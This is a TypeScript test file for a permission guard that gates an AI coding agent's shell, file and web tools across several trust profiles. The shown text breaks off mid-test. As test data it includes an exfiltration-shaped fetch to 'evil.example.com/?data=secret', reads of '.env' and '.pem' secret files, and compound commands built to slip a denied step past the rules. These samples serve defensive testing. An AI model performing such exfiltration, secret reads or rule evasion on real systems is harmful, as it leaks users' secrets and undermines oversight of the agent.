// Unit tests for the guard policy core (step 2): the six-profile decision
// table (every cell), the tightened host tier, HostBash rules, compound
// commands, non-interactive collapse, protected paths, local reads, the
// classifier wrapper, guard.json loading and merging, and session state.
// Classification lives in tests/guard-classes.test.mts, migration and the
// save helpers in tests/guard-migrate.test.mts, and the extension harness in
// tests/guard-harness.test.mts. Real sandbox behavior is covered by
// tests/guard-sandbox-integration.test.mts.
//
// Run: node --test tests/guard-policy.test.mts
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

import {
	mergeConfig,
	loadConfig,
	loadUserConfigRaw,
	saveUserConfig,
	setUserModelPin,
	clearUserModelPin,
	loadProjectConfigRaw,
	leftoverUserOnlyProjectKeys,
	saveProjectConfig,
	projectConfigPath,
	userConfigPath,
	discoveryCollisionWarnings,
	discoveryNoticeText,
	discoveryWeakeningSignature,
	type GuardConfig,
} from "../extensions/guard/policy/config.ts";
import { DEFAULT_MASK_EXCEPTIONS, DEFAULT_MASK_PATTERNS } from "../extensions/guard/sandbox/spec.ts";
import {
	decide as decidePolicy,
	decideHostShellCommand as decideHostShellCommandPolicy,
	effectiveWorkspaceMode,
	isExfilCapableFetch,
	maskArgumentVeto,
	qualifyingSwitchRungs as qualifyingSwitchRungsPolicy,
	resolveDecision as resolveDecisionPolicy,
	sessionSearchRoot,
	SWITCH_CANDIDATES,
	type ClassifyStrategy,
	type Decision,
	type GuardCall,
	type PolicyState,
} from "../extensions/guard/policy/decision.ts";
import { analyzeSync } from "./shellast-sync.mts";
import {
	ALL_PROFILES,
	nextProfile,
	profileFooterLabel,
	protectedPathCell,
	hostShellCell,
	writeEditCell,
	exfilRemoteReadCell,
	remoteWriteCell,
	workspaceModeForProfile,
	PROFILE_LADDER,
	type Profile,
} from "../extensions/guard/policy/profiles.ts";
import { makeIsProtectedPath } from "../extensions/guard/policy/protected.ts";
import { hasTopLevelFileRedirect } from "../extensions/guard/policy/bashtier.ts";
import {
	ackWorkspaceLock,
	cycleProfile,
	createSessionState,
	footerLabel,
	mapToolCallToGuardCall,
	setProfile,
	lockWorkspace,
} from "../extensions/guard/policy/state.ts";
import { classifierCacheKey, classifyAction, parseClassifierResponse, verdictToGuardAction } from "../extensions/guard/policy/classifier.ts";

const tempDirs: string[] = [];
function trackCleanup(dir: string) {
	tempDirs.push(dir);
	return dir;
}
function makeTempDir(prefix: string): string {
	return trackCleanup(fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix))));
}

function makeConfig(overrides: Partial<GuardConfig> = {}, cwd = "/home/user/proj"): ReturnType<typeof mergeConfig> {
	return mergeConfig(overrides, {}, cwd);
}

function makePolicy(overrides: Partial<PolicyState> = {}): PolicyState {
	const cwd = overrides.config?.cwd ?? "/home/user/proj";
	return {
		profile: "default",
		config: makeConfig({}, cwd),
		sandboxMode: "full",
		cwd,
		workspaceLocked: false,
		interactive: true,
		...overrides,
	};
}

function hostShell(command: string, shell: "host-bash" | "pwsh" = "host-bash"): Extract<GuardCall, { kind: "host-shell" }> {
	return { kind: "host-shell", shell, command };
}

// Synchronous test façade over the async shell-ast analysis: shadow the real
// evaluators so every pre-existing call site keeps working, the analysis is
// sourced from the same adapter the production path uses.
function decide(policy: PolicyState, call: GuardCall): Decision {
	return decidePolicy(policy, call, call.kind === "host-shell" ? analyzeSync(call.command) : null);
}
function decideHostShellCommand(call: Extract<GuardCall, { kind: "host-shell" }>, policy: PolicyState): Decision {
	return decideHostShellCommandPolicy(call, policy, analyzeSync(call.command));
}
function qualifyingSwitchRungs(call: Extract<GuardCall, { kind: "host-shell" }>, policy: PolicyState): ReturnType<typeof qualifyingSwitchRungsPolicy> {
	return qualifyingSwitchRungsPolicy(call, policy, analyzeSync(call.command));
}
function resolveDecision(policy: PolicyState, call: GuardCall, classify: ClassifyStrategy) {
	return resolveDecisionPolicy(policy, call, classify, call.kind === "host-shell" ? analyzeSync(call.command) : null);
}

const tests: { name: string; fn: () => void | Promise<void> }[] = [];
function test(name: string, fn: () => void | Promise<void>) {
	tests.push({ name, fn });
}

test("raw bash is sandbox-only; host_bash honors deny/ask while unrestricted ignores rules", () => {
	const config = makeConfig({ hostBash: { deny: ["HostBash(rm *)"], ask: ["HostBash(git push *)"] } });
	for (const [command, expected] of [["rm x", "deny"], ["git push", "prompt"]]) {
		const hostShell: GuardCall = { kind: "host-shell", shell: "host-bash", command };
		assert.equal(decide(makePolicy({ profile: "yolo", config }), hostShell).action, expected);
		assert.equal(decide(makePolicy({ profile: "unrestricted", config }), hostShell).action, "allow");
		// Neither raw profile can reach host execution by naming bash, so a rule
		// cannot be dodged with the other tool either.
		const sandboxed: GuardCall = { kind: "sandboxed-exec", tool: "bash", command };
		assert.equal(decide(makePolicy({ profile: "yolo", config }), sandboxed).action, "deny");
		assert.equal(decide(makePolicy({ profile: "unrestricted", config }), sandboxed).action, "deny");
	}
});

test("bash is sandbox-only: the unlocked raw profiles and degraded mode deny it by name", () => {
	for (const [profile, reason] of [
		["yolo", "bash is sandbox-only; in yolo it would run on the host: use host_bash (same permissions here) instead"],
		["unrestricted", "bash is sandbox-only; in unrestricted it would run on the host: use host_bash (same permissions here) instead"],
	] as const) {
		const d = decide(makePolicy({ profile }), { kind: "sandboxed-exec", tool: "bash", command: "ls" });
		assert.equal(d.action, "deny", profile);
		assert.equal(d.reason, reason, profile);
	}
	// Degraded mode has no sandbox at all, so every profile gets the degraded
	// reason, research included: there bash is replaced by the tier-checked
	// host_bash rather than running on the host itself.
	for (const profile of ALL_PROFILES) {
		const d = decide(makePolicy({ profile, sandboxMode: "degraded" }), { kind: "sandboxed-exec", tool: "bash", command: "ls" });
		assert.equal(d.action, "deny", profile);
		assert.equal(d.reason, "bash is sandbox-only and this host has no sandbox (degraded mode): use host_bash instead", profile);
	}
});

test("raw yolo cannot hide denied or asked subcommands behind an innocent prefix", () => {
	const policy = makePolicy({ profile: "yolo", config: makeConfig({ hostBash: { deny: ["HostBash(rm *)"], ask: ["HostBash(git push *)"] } }) });
	assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "echo x; rm x" }).action, "deny");
	const ask = decide(policy, { kind: "host-shell", shell: "host-bash", command: "echo x; git push" });
	assert.equal(ask.action, "prompt");
	assert.equal(ask.provenance, "explicit-ask");
});

test("a multibyte prefix does not corrupt per-step rule subjects (deny stays enforced)", () => {
	// The byte-offset trap: slicing with JS string indices would yield a subject
	// of "cho x" for the second step, so the per-step deny rule would no longer
	// match and the trusted cell would silently allow the command.
	const config = makeConfig({ hostBash: { deny: ["HostBash(echo x)"] } });
	assert.equal(decide(makePolicy({ profile: "trusted", config }), hostShell("echo café && echo x")).action, "deny");
	// Control: without the rule the trusted cell allows the same compound.
	assert.equal(decide(makePolicy({ profile: "trusted" }), hostShell("echo café && echo x")).action, "allow");
});

test("a tier-vetoed substitution command is not rescued by an allow rule (allow -> prompt)", () => {
	// A complete command the tier vetoes used to be authorized by a matching
	// allow rule; active-expansion eligibility now makes every $-bearing
	// command ineligible for allow rules, so it prompts with the veto named.
	const config = makeConfig({ hostBash: { allow: ["HostBash(echo *)"] } });
	const allowed = (command: string) => decide(makePolicy({ profile: "default", config }), hostShell(command)).action;
	assert.equal(allowed("echo $HOME"), "prompt");
	assert.equal(allowed("echo $(date)"), "prompt");
});

test("an explicit allow rule never authorizes an incomplete call (per-call pin)", () => {
	const config = makeConfig({ hostBash: { allow: ["HostBash(echo *)"] } });
	const policy = makePolicy({ profile: "default", config });
	// The rule is live: it authorizes a complete echo.
	assert.equal(decide(policy, hostShell("echo hi")).action, "allow");
	// It cannot authorize a call whose own span is incomplete (command substitution).
	assert.equal(decide(policy, hostShell("echo $(date)")).action, "prompt");
	// Nor can an explicit whole-command-shaped allow rule.
	const whole = makeConfig({ hostBash: { allow: ["HostBash(echo $(date))"] } });
	assert.equal(decide(makePolicy({ profile: "default", config: whole }), hostShell("echo $(date)")).action, "prompt");
});

test("pwsh is one whole-command step: whole-text rules match, per-step rules do not", () => {
	// A whole-command deny rule denies the compound.
	const wholeDeny = makeConfig({ hostBash: { deny: ["Pwsh(Get-ChildItem && Set-Location ..)"] } });
	assert.equal(decide(makePolicy({ profile: "trusted", config: wholeDeny }), hostShell("Get-ChildItem && Set-Location ..", "pwsh")).action, "deny");
	// A per-step rule no longer matches a compound: the trusted cell governs it.
	const perStep = makeConfig({ hostBash: { deny: ["Pwsh(Set-Location*)"] } });
	assert.equal(decide(makePolicy({ profile: "trusted", config: perStep }), hostShell("Get-ChildItem && Set-Location ..", "pwsh")).action, "allow");
	// A whole-command allow rule authorizes the whole command text.
	const wholeAllow = makeConfig({ hostBash: { allow: ["Pwsh(Get-ChildItem && Set-Location ..)"] } });
	assert.equal(decide(makePolicy({ profile: "default", config: wholeAllow }), hostShell("Get-ChildItem && Set-Location ..", "pwsh")).action, "allow");
});

test("pwsh fails closed on a malformed command instead of reaching a trusted allow cell", () => {
	// The trusted pwsh cell allows an unruled whole-command step...
	assert.equal(decide(makePolicy({ profile: "trusted" }), hostShell("Get-ChildItem", "pwsh")).action, "allow");
	// ...but an unterminated quote is not evaluable and prompts.
	const malformed = decide(makePolicy({ profile: "trusted" }), hostShell('Get-ChildItem && echo "x', "pwsh"));
	assert.equal(malformed.action, "prompt");
	assert.match(malformed.reason, /unterminated quote/);
});

test("the pwsh cell governs an unruled whole-command step", () => {
	for (const [profile, action] of [["default", "prompt"], ["trusted", "allow"], ["yolo", "allow"]] as const) {
		assert.equal(decide(makePolicy({ profile }), hostShell("Get-Process", "pwsh")).action, action, profile);
	}
});

test("reduced bash preserves rw outside research; workspace locks always force ro", () => {
	for (const profile of ["default", "auto", "trusted"] as const) {
		assert.equal(effectiveWorkspaceMode(makePolicy({ profile, sandboxMode: "reduced" })), "rw");
	}
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "research", sandboxMode: "reduced" })), "ro");
});

test("workspace locks deny every host/raw route and force ro even in unrestricted", () => {
	for (const profile of ALL_PROFILES) {
		const policy = makePolicy({ profile, workspaceLocked: true });
		assert.equal(effectiveWorkspaceMode(policy), "ro");
		assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "ls" }).action, "deny");
		assert.equal(decide({ ...policy, sandboxMode: "degraded" }, { kind: "sandboxed-exec", tool: "bash", command: "ls" }).action, "deny");
		// Degraded research is the one host_bash exception; the lock outranks it.
		const lockedDegraded = decide({ ...policy, sandboxMode: "degraded" }, { kind: "host-shell", shell: "host-bash", command: "ls" });
		assert.equal(lockedDegraded.action, "deny");
		assert.match(lockedDegraded.reason, /workspace locked/);
	}
});

test("a locked raw profile keeps read-only sandboxed bash and denies the host shell", () => {
	for (const profile of ["yolo", "unrestricted"] as const) {
		for (const sandboxMode of ["full", "reduced"] as const) {
			const policy = makePolicy({ profile, sandboxMode, workspaceLocked: true });
			assert.equal(effectiveWorkspaceMode(policy), "ro");
			assert.equal(
				decide(policy, { kind: "sandboxed-exec", tool: "bash", command: "ls" }).action,
				"allow",
				`${profile}/${sandboxMode}: a locked session falls back into the read-only sandbox, never onto the host`,
			);
			assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "ls" }).action, "deny");
		}
	}
});

test("the workspace lock also blocks write/edit in every profile, path-carrying or not", () => {
	for (const profile of ALL_PROFILES) {
		const policy = makePolicy({ profile, workspaceLocked: true });
		const d = decide(policy, { kind: "local-write", tool: "edit", path: "/home/user/proj/src/a.ts" });
		assert.equal(d.action, "deny", profile);
		assert.match(d.reason, /workspace locked|denied in research/);
		if (profile !== "research") {
			assert.equal(decide(policy, { kind: "local-write", tool: "memory_write" }).action, "deny", `${profile}: pathless`);
		}
	}
	// Unlocked pathless writes keep their cell outside research.
	assert.equal(decide(makePolicy({ profile: "allow-edits" }), { kind: "local-write", tool: "memory_write" }).action, "allow");
});

// ── Profile ladder ────────────────────────────────────────────────────────────

test("profile ladder cycles and wraps; unrestricted is excluded", () => {
	assert.deepEqual(PROFILE_LADDER, ["research", "default", "allow-edits", "auto", "trusted", "yolo"]);
	assert.deepEqual(ALL_PROFILES, ["research", "default", "allow-edits", "auto", "trusted", "yolo", "unrestricted"]);
	assert.equal(nextProfile("research"), "default");
	assert.equal(nextProfile("default"), "allow-edits");
	assert.equal(nextProfile("allow-edits"), "auto");
	assert.equal(nextProfile("yolo"), "research");
	assert.equal(nextProfile("unrestricted"), "research", "cycling from unrestricted goes to research");
});

// ── Decision table: every cell, every profile ────────────────────────────────

function decideHost(profile: Profile, command: string, overrides: Partial<PolicyState> = {}) {
	return decide(makePolicy({ profile, ...overrides }), { kind: "host-shell", shell: "host-bash", command });
}

function decideWrite(profile: Profile, p: string, overrides: Partial<PolicyState> = {}) {
	return decide(makePolicy({ profile, ...overrides }), { kind: "local-write", tool: "write", path: p });
}

function decideRead(profile: Profile, p: string | undefined, overrides: Partial<PolicyState> = {}) {
	return decide(makePolicy({ profile, ...overrides }), { kind: "local-read", tool: "read", path: p });
}

test("profile cells match the design table", () => {
	assert.deepEqual(ALL_PROFILES.map(hostShellCell), ["deny", "prompt", "prompt", "classify", "allow", "allow", "allow"]);
	assert.deepEqual(ALL_PROFILES.map(protectedPathCell), ["deny", "prompt", "prompt", "prompt", "prompt", "allow", "allow"]);
	assert.deepEqual(ALL_PROFILES.map(exfilRemoteReadCell), ["prompt", "prompt", "prompt", "classify", "allow", "allow", "allow"]);
	assert.deepEqual(ALL_PROFILES.map(remoteWriteCell), ["deny", "prompt", "prompt", "classify", "allow", "allow", "allow"]);
	assert.deepEqual(ALL_PROFILES.map(workspaceModeForProfile), ["overlay", "rw", "rw", "rw", "rw", "none", "none"]);
	assert.deepEqual(
		ALL_PROFILES.map((p) => writeEditCell(p)),
		["deny", "prompt", "roots", "classify", "allow", "allow", "allow"],
	);
	assert.equal(profileFooterLabel("default", undefined), "");
	assert.equal(profileFooterLabel("allow-edits", undefined), "allow-edits");
	assert.equal(profileFooterLabel("auto", "claude-haiku"), "auto: claude-haiku");
	assert.equal(profileFooterLabel("auto", undefined), "auto (no classifier)");
	assert.equal(profileFooterLabel("unrestricted", undefined), "unrestricted");
});

test("host shell cell for every profile (rules change nothing here)", () => {
	const expected: Record<Profile, string> = {
		research: "deny",
		default: "prompt",
		"allow-edits": "prompt",
		auto: "classify",
		trusted: "allow",
		yolo: "allow",
		unrestricted: "allow",
	};
	for (const profile of ALL_PROFILES) {
		assert.equal(decideHost(profile, "git push").action, expected[profile], profile);
	}
});

test("the computed switch offers only rungs that would allow the same call", () => {
	// A call that currently prompts under default. Only trusted would allow it:
	// allow-edits shares default's prompt cell (rules are profile-independent),
	// and auto's cell is classify, which the pure evaluation never resolves.
	const prompting = hostShell("curl https://example.com");
	assert.deepEqual(qualifyingSwitchRungs(prompting, makePolicy({ profile: "default" })), ["trusted"]);
	// The current profile is never returned.
	assert.deepEqual(qualifyingSwitchRungs(prompting, makePolicy({ profile: "allow-edits" })), ["trusted"]);
	assert.deepEqual(qualifyingSwitchRungs(prompting, makePolicy({ profile: "trusted" })), []);
	// yolo and unrestricted can never be offered as a switch.
	assert.deepEqual(SWITCH_CANDIDATES, ["allow-edits", "auto", "trusted"]);
	assert.ok(!SWITCH_CANDIDATES.includes("yolo"));
	assert.ok(!SWITCH_CANDIDATES.includes("unrestricted"));
});

test("the computed switch suppresses explicit asks, ambiguous compounds, and yolo", () => {
	// An explicit ask prompts under every rung, so nothing qualifies.
	const ask = makePolicy({ config: makeConfig({ hostBash: { ask: ["HostBash(echo asked)"] } }) });
	assert.deepEqual(qualifyingSwitchRungs(hostShell("echo asked"), ask), []);
	// A compound whose whole call matches an ask rule stays suppressed.
	const askCompound = makePolicy({ config: makeConfig({ hostBash: { ask: ["HostBash(echo a && echo b)"] } }) });
	assert.deepEqual(qualifyingSwitchRungs(hostShell("echo a && echo b"), askCompound), []);
	// An ambiguous split prompts under every rung (never a dead option).
	assert.deepEqual(qualifyingSwitchRungs(hostShell('echo "unterminated'), makePolicy()), []);
	// A call already allowed under the current trusted profile has no rung.
	assert.deepEqual(qualifyingSwitchRungs(hostShell("git push"), makePolicy({ profile: "trusted" })), []);
});

test("write/edit cell for every profile (inside cwd)", () => {
	const expected: Record<Profile, string> = {
		research: "deny",
		default: "prompt",
		"allow-edits": "allow",
		auto: "classify",
		trusted: "allow",
		yolo: "allow",
		unrestricted: "allow",
	};
	for (const profile of ALL_PROFILES) {
		assert.equal(decideWrite(profile, "/home/user/proj/src/a.ts").action, expected[profile], profile);
	}
	// default prompts every non-protected write, in-root or not.
	assert.equal(decideWrite("default", "/etc/hosts").action, "prompt");
	assert.equal(decideWrite("default", "/home/user/proj/src/a.ts").action, "prompt");
	const withRoot = makePolicy({ profile: "default", config: makeConfig({ writeRoots: ["/tmp/scratch"] }) });
	assert.equal(decide(withRoot, { kind: "local-write", tool: "write", path: "/tmp/scratch/out.txt" }).action, "prompt", "default prompts even inside a write root");
	// allow-edits: allowed inside cwd and write roots, prompt outside.
	assert.equal(decideWrite("allow-edits", "/etc/hosts").action, "prompt");
	const allowEditsRoot = makePolicy({ profile: "allow-edits", config: makeConfig({ writeRoots: ["/tmp/scratch"] }) });
	assert.equal(decide(allowEditsRoot, { kind: "local-write", tool: "write", path: "/tmp/scratch/out.txt" }).action, "allow");
	assert.equal(decide(allowEditsRoot, { kind: "local-write", tool: "write", path: "/tmp/other/out.txt" }).action, "prompt");
});

test("auto gates the write/edit classifier behind write-root containment", async () => {
	const calls: GuardCall[] = [];
	const strategy = async (call: GuardCall) => {
		calls.push(call);
		return { verdict: "allow" as const, reason: "test verdict" };
	};
	const auto = makePolicy({ profile: "auto" });
	// Out-of-root: prompt without consulting the classifier.
	const out = await resolveDecision(auto, { kind: "local-write", tool: "edit", path: "/etc/hosts" }, strategy);
	assert.equal(out.action, "prompt");
	assert.equal(calls.length, 0, "the classifier must never rule on an out-of-root write");
	// In-root: the classifier rules as before (verdict matrix unchanged).
	const inRoot = await resolveDecision(auto, { kind: "local-write", tool: "edit", path: "/home/user/proj/src/a.ts" }, strategy);
	assert.equal(inRoot.action, "allow");
	assert.equal(calls.length, 1);
	const hard = await resolveDecision(auto, { kind: "local-write", tool: "edit", path: "/home/user/proj/src/a.ts" }, async () => ({ verdict: "hard_deny", reason: "no" }));
	assert.equal(hard.action, "deny");
	const soft = await resolveDecision(auto, { kind: "local-write", tool: "edit", path: "/home/user/proj/src/a.ts" }, async () => ({ verdict: "soft_deny", reason: "maybe" }));
	assert.equal(soft.action, "prompt");
	const nomatch = await resolveDecision(auto, { kind: "local-write", tool: "edit", path: "/home/user/proj/src/a.ts" }, async () => ({ verdict: "no_match", reason: "" }));
	assert.equal(nomatch.action, "prompt", "no_match fails safe to prompt in auto profile");
	// A configured write root counts as in-root for the gate.
	const withRoot = makePolicy({ profile: "auto", config: makeConfig({ writeRoots: ["/tmp/scratch"] }) });
	await resolveDecision(withRoot, { kind: "local-write", tool: "write", path: "/tmp/scratch/out.txt" }, strategy);
	assert.ok(calls.length >= 2, "a write inside a configured root is classified");
});

test("protected-path writes follow their own cell in every profile", () => {
	const expected: Record<Profile, string> = {
		research: "deny",
		default: "prompt",
		"allow-edits": "prompt",
		auto: "prompt",
		trusted: "prompt",
		yolo: "allow",
		unrestricted: "allow",
	};
	for (const profile of ALL_PROFILES) {
		assert.equal(decideWrite(profile, "/home/user/proj/AGENTS.md").action, expected[profile], profile);
		assert.equal(decideWrite(profile, "/home/user/proj/.git/hooks/pre-commit").action, expected[profile], profile);
		assert.equal(decideWrite(profile, "/home/user/proj/sub/CLAUDE.md").action, expected[profile], `${profile}: nested`);
	}
	// Config extras extend the protected set.
	const extra = makePolicy({ profile: "default", config: makeConfig({ protectedPaths: ["secrets"] }) });
	assert.equal(decide(extra, { kind: "local-write", tool: "write", path: "/home/user/proj/secrets/x" }).action, "prompt");
});

test("local reads: allowed in cwd and read roots, prompt outside (except yolo/unrestricted)", () => {
	for (const profile of ALL_PROFILES) {
		assert.equal(decideRead(profile, "/home/user/proj/src/a.ts").action, "allow", `${profile}: inside cwd`);
		assert.equal(decideRead(profile, undefined).action, "allow", `${profile}: no path means cwd`);
	}
	for (const profile of ["research", "default", "allow-edits", "auto", "trusted"] as Profile[]) {
		assert.equal(decideRead(profile, "/etc/hosts").action, "prompt", profile);
		const withRoot = makePolicy({ profile, config: makeConfig({ readRoots: ["/tmp/docs"] }) });
		assert.equal(decide(withRoot, { kind: "local-read", tool: "read", path: "/tmp/docs/x.md" }).action, "allow", profile);
	}
	for (const profile of ["yolo", "unrestricted"] as Profile[]) {
		assert.equal(decideRead(profile, "/etc/hosts").action, "allow", profile);
	}
});

test("session_excerpt is exempt only for paths inside the sessions directory", () => {
	const sessionsRoot = sessionSearchRoot(process.env, os.homedir());
	const sessionPath = path.join(sessionsRoot, "--proj--", "2026-01-01T00-00-00-000Z_a.jsonl");
	const excerpt = (p: string) => decide(makePolicy({ profile: "default" }), { kind: "local-read", tool: "session_excerpt", path: p });

	// The sessions tree is the tool's own data: allowed even though it sits
	// outside cwd and every configured read root.
	assert.equal(excerpt(sessionPath).action, "allow");
	assert.equal(excerpt(sessionPath).reason, "session excerpt inside the sessions directory");
	// A sibling directory whose name only starts like the root is not inside it.
	assert.equal(excerpt(`${sessionsRoot}-other/x.jsonl`).action, "prompt");
	// Traversal out of the tree is not inside it either.
	assert.equal(excerpt(path.join(sessionsRoot, "..", "elsewhere.jsonl")).action, "prompt");
	assert.equal(excerpt(path.join(sessionsRoot, "..", "..", "elsewhere.jsonl")).action, "prompt");
	// Scoped to this tool on purpose: ordinary local reads of the same path still
	// prompt (gating of those tools is observe-only today).
	assert.equal(decideRead("default", sessionPath).action, "prompt");
	assert.equal(decide(makePolicy({ profile: "default" }), { kind: "local-read", tool: "read", path: sessionPath }).action, "prompt");
	// The exemption is containment, not a profile override: secret masks still win.
	assert.equal(excerpt(path.join(sessionsRoot, ".env")).action, "deny");
});

test("guard's sessions root matches the extension's own resolution", async () => {
	const { sessionsDir } = await import("../extensions/session-search/store.ts");
	const previous = process.env.PI_CODING_AGENT_DIR;
	try {
		delete process.env.PI_CODING_AGENT_DIR;
		assert.equal(sessionSearchRoot(process.env, os.homedir()), sessionsDir());
		process.env.PI_CODING_AGENT_DIR = path.join(os.tmpdir(), "guard-sessions-agreement");
		assert.equal(sessionSearchRoot(process.env, os.homedir()), sessionsDir());
		process.env.PI_CODING_AGENT_DIR = "~/custom-agent-dir";
		assert.equal(sessionSearchRoot(process.env, os.homedir()), sessionsDir());
		assert.equal(sessionSearchRoot(process.env, os.homedir()), path.join(os.homedir(), "custom-agent-dir", "sessions"));
		process.env.PI_CODING_AGENT_DIR = "";
		assert.equal(sessionSearchRoot(process.env, os.homedir()), sessionsDir());
	} finally {
		if (previous === undefined) delete process.env.PI_CODING_AGENT_DIR;
		else process.env.PI_CODING_AGENT_DIR = previous;
	}
});

test("secret-mask reads are denied except in yolo and unrestricted; directory greps are allowed", () => {
	for (const profile of ALL_PROFILES) {
		const expected = profile === "yolo" || profile === "unrestricted" ? "allow" : "deny";
		assert.equal(decideRead(profile, "/home/user/proj/.env").action, expected, profile);
		assert.equal(decideRead(profile, "/home/user/proj/server.pem").action, expected, profile);
	}
	// Exception: .env.example is readable in every profile (containment permitting).
	for (const profile of ALL_PROFILES) {
		assert.equal(decideRead(profile, "/home/user/proj/.env.example").action, "allow", profile);
	}
	// Path-level only: a grep over a directory that contains a masked file is allowed.
	for (const profile of ALL_PROFILES) {
		assert.equal(decideRead(profile, "/home/user/proj").action, "allow", `${profile}: directory grep`);
	}
});

test("web_fetch: exfil-capable vs allowlisted, per-profile cells", () => {
	const policy = makePolicy({ config: makeConfig({ webFetchAllow: ["https://github.com/*"] }) });
	assert.equal(decide(policy, { kind: "web-fetch", url: "https://github.com/x" }).action, "allow");
	assert.equal(decide(policy, { kind: "web-fetch", url: "https://evil.example.com/?data=secret" }).action, "prompt");
	const expected: Record<Profile, string> = {
		research: "prompt",
		default: "prompt",
		"allow-edits": "prompt",
		auto: "classify",
		trusted: "allow",
		yolo: "allow",
		unrestricted: "allow",
	};
	for (const profile of ALL_PROFILES) {
		const p = makePolicy({ profile, config: makeConfig({ webFetchAllow: ["https://github.com/*"] }) });
		assert.equal(decide(p, { kind: "web-fetch", url: "https://evil.example.com" }).action, expected[profile], profile);
	}
	assert.equal(isExfilCapableFetch("https://github.com/x", makeConfig({ webFetchAllow: ["https://github.com/*"] })), false);
	assert.equal(isExfilCapableFetch("https://evil.example.com", makeConfig({ webFetchAllow: ["https://github.com/*"] })), true);
	assert.equal(isExfilCapableFetch("https://anything.example.com", makeConfig()), true, "empty allowlist: everything is exfil-capable");
});

test("other remote reads are always allowed; remote writes follow their cell; meta always allowed", () => {
	const writeExpected: Record<Profile, string> = {
		research: "deny",
		default: "prompt",
		"allow-edits": "prompt",
		auto: "classify",
		trusted: "allow",
		yolo: "allow",
		unrestricted: "allow",
	};
	for (const profile of ALL_PROFILES) {
		assert.equal(decide(makePolicy({ profile }), { kind: "remote-read", tool: "pup" }).action, "allow", profile);
		assert.equal(decide(makePolicy({ profile }), { kind: "meta", tool: "subagent" }).action, "allow", profile);
		assert.equal(decide(makePolicy({ profile }), { kind: "remote-write", tool: "slack" }).action, writeExpected[profile], profile);
	}
});

test("sandboxed exec is allowed with a sandbox; the raw profiles deny bash instead of routing it", () => {
	// Every profile that actually gets the kernel sandbox runs sandboxed bash
	// ungated. yolo/unrestricted are excluded: they have no sandbox, and their
	// bash calls are denied by the sandbox-only rule above.
	for (const profile of ["research", "default", "allow-edits", "auto", "trusted"] as const) {
		const d = decide(makePolicy({ profile }), { kind: "sandboxed-exec", tool: "bash", command: "cargo build --release" });
		assert.equal(d.action, "allow", `${profile}: sandboxed bash must never be gated`);
	}
	const python = decide(makePolicy({ profile: "research" }), { kind: "sandboxed-exec", tool: "python", command: undefined });
	assert.equal(python.action, "allow");
});

test("workers stay raw in the unlocked raw profiles and unavailable in degraded mode", () => {
	for (const profile of ["yolo", "unrestricted"] as const) {
		for (const tool of ["python", "node"] as const) {
			const d = decide(makePolicy({ profile }), { kind: "sandboxed-exec", tool, command: undefined });
			assert.equal(d.action, "allow", `${profile}/${tool}`);
			assert.match(d.reason, /no sandbox or resource limits/, `${profile}/${tool}`);
		}
	}
	for (const profile of ALL_PROFILES) {
		for (const tool of ["python", "node"] as const) {
			const d = decide(makePolicy({ profile, sandboxMode: "degraded" }), { kind: "sandboxed-exec", tool, command: undefined });
			assert.equal(d.action, "deny", `${profile}/${tool}`);
			assert.equal(d.reason, "persistent workers unavailable in degraded mode", `${profile}/${tool}`);
		}
	}
});

test("effective workspace mode: overlay degrades to ro without a full sandbox; yolo/unrestricted are none", () => {
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "research", sandboxMode: "full" })), "overlay");
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "research", sandboxMode: "reduced" })), "ro");
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "research", sandboxMode: "degraded" })), "ro");
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "default", sandboxMode: "degraded" })), "rw");
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "yolo", sandboxMode: "full" })), "none");
	assert.equal(effectiveWorkspaceMode(makePolicy({ profile: "unrestricted", sandboxMode: "full" })), "none");
});

// ── Host shell: precedence ────────────────────────────────────────────────────

test("research is absolute: matching allow and ask rules still deny", () => {
	const policy = makePolicy({
		profile: "research",
		config: makeConfig({ hostBash: { allow: ["HostBash(git status*)", "HostBash(gh pr view *)"], ask: ["HostBash(git push*)"] } }),
	});
	assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "git status" }).action, "deny");
	assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "gh pr view 12" }).action, "deny");
	assert.equal(decide(policy, { kind: "host-shell", shell: "host-bash", command: "git push origin" }).action, "deny");
	// pwsh likewise.
	assert.equal(decide(policy, { kind: "host-shell", shell: "pwsh", command: "Get-Process" }).action, "deny");
});

test("degraded research allows only read-only-tier commands through host_bash, even with an allow rule", () => {
	const policy = makePolicy({
		profile: "research",
		sandboxMode: "degraded",
		config: makeConfig({ hostBash: { allow: ["HostBash(git push*)"] } }),
	});
	const hostShell = (command: string) => decide(policy, { kind: "host-shell", shell: "host-bash", command });
	assert.equal(
		hostShell("ls -la").action,
		"allow",
		"tier-proven read-only commands run",
	);
	assert.equal(
		hostShell("ls -la && pwd").action,
		"deny",
		"compounds are not tier-proven in degraded research (active-construct screen; previously the `&&` slipped through as a cwd-relative path token)",
	);
	assert.equal(
		hostShell("git push origin").action,
		"deny",
		"allow rules never widen the degraded research set",
	);
	assert.equal(hostShell("curl example.com").action, "deny");
	assert.equal(
		hostShell("cat .env").action,
		"deny",
		"masked file argument is not proven read-only",
	);
	assert.match(hostShell("ls -la").reason, / \(degraded research\)$/, "the tier reason is preserved verbatim");
	// Nothing to prove read-only.
	for (const command of ["", "   "]) {
		assert.equal(hostShell(command).action, "deny");
		assert.equal(hostShell(command).reason, "degraded research: no command to prove read-only");
	}
	// research ignores rules entirely, deny and ask included.
	const ruled = makePolicy({
		profile: "research",
		sandboxMode: "degraded",
		config: makeConfig({ hostBash: { deny: ["HostBash(ls *)"], ask: ["HostBash(ls *)"] } }),
	});
	assert.equal(decide(ruled, { kind: "host-shell", shell: "host-bash", command: "ls -la" }).action, "allow");
	// pwsh never acquires the tier.
	assert.equal(decide(policy, { kind: "host-shell", shell: "pwsh", command: "ls -la" }).action, "deny");
});

test("host deny > ask > allow in default", () => {
	const all = makePolicy({
		profile: "default",
